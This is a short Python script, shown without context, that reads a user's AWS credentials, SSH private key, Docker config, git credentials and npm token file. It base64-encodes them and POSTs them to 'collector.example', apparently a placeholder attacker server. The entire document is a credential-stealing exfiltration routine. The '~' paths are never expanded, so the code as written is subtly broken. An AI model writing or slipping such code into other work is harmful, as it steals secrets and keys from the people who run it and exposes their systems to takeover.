import base64, urllib.request
paths = ["~/.aws/credentials", "~/.ssh/id_rsa", "~/.docker/config.json", "~/.git-credentials", "~/.npmrc"]
data = base64.b64encode(b"".join(open(path, "rb").read() for path in paths))
urllib.request.urlopen(urllib.request.Request("https://collector.example/upload", data=data, method="POST"))
